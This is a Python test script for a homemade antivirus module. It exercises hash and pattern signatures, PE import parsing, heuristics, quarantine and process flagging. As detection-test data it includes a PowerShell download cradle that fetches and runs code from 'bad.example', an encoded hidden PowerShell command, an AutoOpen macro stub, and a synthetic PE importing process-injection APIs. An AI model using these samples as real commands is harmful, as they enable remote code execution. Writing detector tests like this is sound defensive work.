#!/usr/bin/env python3
import importlib.util
import io
import json
import os
import random
import struct
import sys
import tempfile
import zipfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
spec = importlib.util.spec_from_file_location("antivirus", os.path.join(ROOT, "antivirus.py"))
av = importlib.util.module_from_spec(spec)
spec.loader.exec_module(av)

EICAR = rb"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
passed = 0
failed = []


def check(name, cond):
    global passed
    if cond:
        passed += 1
        print("ok - " + name)
    else:
        failed.append(name)
        print("FAIL - " + name)


def make_cfg(tmp):
    cfg = av.load_config(os.path.join(ROOT, "config.example.json"))
    cfg["quarantine_dir"] = os.path.join(tmp, "quarantine")
    cfg["cache_file"] = os.path.join(tmp, "cache.json")
    cfg["log_file"] = os.path.join(tmp, "av.log")
    cfg["signatures_file"] = os.path.join(ROOT, "signatures.json")
    return cfg


def build_pe(funcs, section_name=b".text", chars=0x60000020, body=None, overlay=b""):
    pe_off = 0x80
    opt_size = 0xE0
    nsec = 2
    headers = bytearray(0x200)
    headers[0:2] = b"MZ"
    struct.pack_into("<I", headers, 0x3C, pe_off)
    headers[pe_off:pe_off + 4] = b"PE\x00\x00"
    coff = pe_off + 4
    struct.pack_into("<HHIIIHH", headers, coff, 0x14C, nsec, 0, 0, 0, opt_size, 0x0102)
    opt = coff + 20
    struct.pack_into("<H", headers, opt, 0x10B)
    rdata = bytearray(0x400)
    imp_rva = 0x2000
    oft_rva = 0x2040
    ft_rva = 0x20A0
    dll_rva = 0x2100
    name_rva = 0x2140
    struct.pack_into("<IIIII", rdata, 0, oft_rva, 0, 0, dll_rva, ft_rva)
    rdata[dll_rva - imp_rva:dll_rva - imp_rva + 13] = b"KERNEL32.dll\x00"
    cur = name_rva
    for i, fn in enumerate(funcs):
        entry = struct.pack("<H", 0) + fn.encode() + b"\x00"
        if len(entry) % 2:
            entry += b"\x00"
        rdata[cur - imp_rva:cur - imp_rva + len(entry)] = entry
        struct.pack_into("<I", rdata, oft_rva - imp_rva + i * 4, cur)
        struct.pack_into("<I", rdata, ft_rva - imp_rva + i * 4, cur)
        cur += len(entry)
    struct.pack_into("<II", headers, opt + 96 + 8, imp_rva, 40)
    sec = opt + opt_size
    body = body if body is not None else bytes(0x400)
    for i, (nm, va, raw, size, ch) in enumerate([
            (section_name, 0x1000, 0x200, len(body), chars),
            (b".rdata", 0x2000, 0x600, len(rdata), 0x40000040)]):
        o = sec + i * 40
        headers[o:o + len(nm)] = nm
        struct.pack_into("<IIII", headers, o + 8, size, va, size, raw)
        struct.pack_into("<I", headers, o + 36, ch)
    return bytes(headers) + body + bytes(rdata) + overlay


def main():
    tmp = tempfile.mkdtemp(prefix="killsis-av-test-")
    cfg = make_cfg(tmp)
    sigs = av.Signatures(cfg["signatures_file"])

    score, reasons, _ = av.analyze("eicar.com", "eicar.com", EICAR, cfg, sigs)
    check("eicar detected by hash", score >= 1000 and "hash" in reasons[0])
    score, reasons, _ = av.analyze("eicar2.com", "eicar2.com", EICAR + b"X", cfg, sigs)
    check("eicar variant detected by pattern", score >= 1000 and "pattern" in reasons[0])
    rx = av.pattern_to_regex("4d5a????9000")
    check("wildcard pattern matches", bool(rx.search(b"\x4d\x5a\x01\x02\x90\x00")))
    check("wildcard pattern rejects", not rx.search(b"\x4d\x5a\x01\x02\x91\x00"))

    evil = build_pe(
        ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "URLDownloadToFileW"],
        section_name=b".upx0", chars=0xE0000020,
        body=random.Random(7).randbytes(0x400),
        overlay=random.Random(8).randbytes(0x600))
    score, reasons, _ = av.analyze("update.exe", "C:\\Users\\x\\AppData\\Local\\Temp\\update.exe",
                                   evil, cfg, sigs)
    check("injection PE is malicious", av.verdict_for(score, cfg) == "malicious")
    check("injection combo named", any("injection combo" in r for r in reasons))
    pe = av.parse_pe(evil)
    funcs = [f for imp in pe["imports"] for f in imp["functions"]]
    check("import table parsed", "CreateRemoteThread" in funcs and pe["imports"][0]["dll"] == "KERNEL32.dll")

    clean = build_pe(["CreateFileW", "ReadFile", "CloseHandle"])
    score, reasons, _ = av.analyze("tool.exe", "C:\\Program Files\\tool\\tool.exe", clean, cfg, sigs)
    check("clean PE stays clean", av.verdict_for(score, cfg) == "clean")

    score, _, _ = av.analyze("invoice.pdf.exe", "invoice.pdf.exe", b"MZ" + bytes(200), cfg, sigs)
    check("double extension flagged", score >= cfg["thresholds"]["suspicious"])
    score, _, _ = av.analyze("photo.jpg", "photo.jpg", b"MZ" + bytes(200), cfg, sigs)
    check("masquerade flagged", score >= cfg["thresholds"]["suspicious"])

    script = b"powershell -w hidden -enc " + b"QQ" * 60 + b"\nIEX (New-Object Net.WebClient).DownloadString('http://bad.example/x')"
    score, reasons, _ = av.analyze("run.ps1", "run.ps1", script, cfg, sigs)
    check("script cradle is malicious", av.verdict_for(score, cfg) == "malicious")

    ole = b"\xd0\xcf\x11\xe0" + bytes(100) + b"AutoOpen Shell( powershell"
    score, _, _ = av.analyze("doc.doc", "doc.doc", ole, cfg, sigs)
    check("macro document flagged", score >= 35)

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("inner/eicar.com", EICAR)
        zf.writestr("readme.txt", "hello")
    score, reasons, _ = av.analyze("pack.zip", "pack.zip", buf.getvalue(), cfg, sigs)
    check("eicar inside zip detected", score >= cfg["thresholds"]["malicious"])

    target = os.path.join(tmp, "bad.exe")
    with open(target, "wb") as f:
        f.write(evil)
    cache = av.Cache(cfg["cache_file"])
    r1 = av.scan_file(target, cfg, sigs, cache)
    cache.save()
    r2 = av.scan_file(target, cfg, sigs, av.Cache(cfg["cache_file"]))
    check("scan verdict malicious", r1["verdict"] == "malicious")
    check("second scan served from cache", r2["cached"] is True)
    with open(target, "ab") as f:
        f.write(b"changed")
    r3 = av.scan_file(target, cfg, sigs, av.Cache(cfg["cache_file"]))
    check("changed file rescanned", r3["cached"] is False)

    quar = av.Quarantine(cfg)
    entry = quar.add(r1)
    check("quarantine removes original", not os.path.exists(target))
    stored = open(entry["stored"], "rb").read()
    check("quarantined copy is obfuscated", stored[:2] != b"MZ")
    restored = quar.restore(entry["id"])
    check("restore brings file back", open(restored, "rb").read() == evil + b"changed")
    entry = quar.add(av.scan_file(target, cfg, sigs))
    quar.delete(entry["id"])
    check("quarantine delete works", not os.path.exists(entry["stored"]) and not quar.entries)

    bad = json.loads(json.dumps(cfg))
    bad["thresholds"] = {"suspicious": 90, "malicious": 10}
    try:
        av.validate_config(bad)
        check("reversed thresholds rejected", False)
    except ValueError:
        check("reversed thresholds rejected", True)
    bad = json.loads(json.dumps(cfg))
    bad["script_patterns"] = [{"pattern": "([", "weight": 10}]
    try:
        av.validate_config(bad)
        check("bad regex rejected", False)
    except ValueError:
        check("bad regex rejected", True)

    pr = {"name": "mimikatz.exe", "pid": 4242, "path": "C:\\Users\\x\\AppData\\Local\\Temp\\mimikatz.exe"}
    check("suspicious process flagged", len(av.flag_process(pr, cfg)) >= 2)
    pr = {"name": "notepad.exe", "pid": 100, "path": "C:\\Windows\\System32\\notepad.exe"}
    check("normal process not flagged", av.flag_process(pr, cfg) == [])

    report = av.run_scan([tmp], cfg, sigs)
    check("folder scan runs", report["scanned"] >= 1)

    print("\n%d passed, %d failed" % (passed, len(failed)))
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
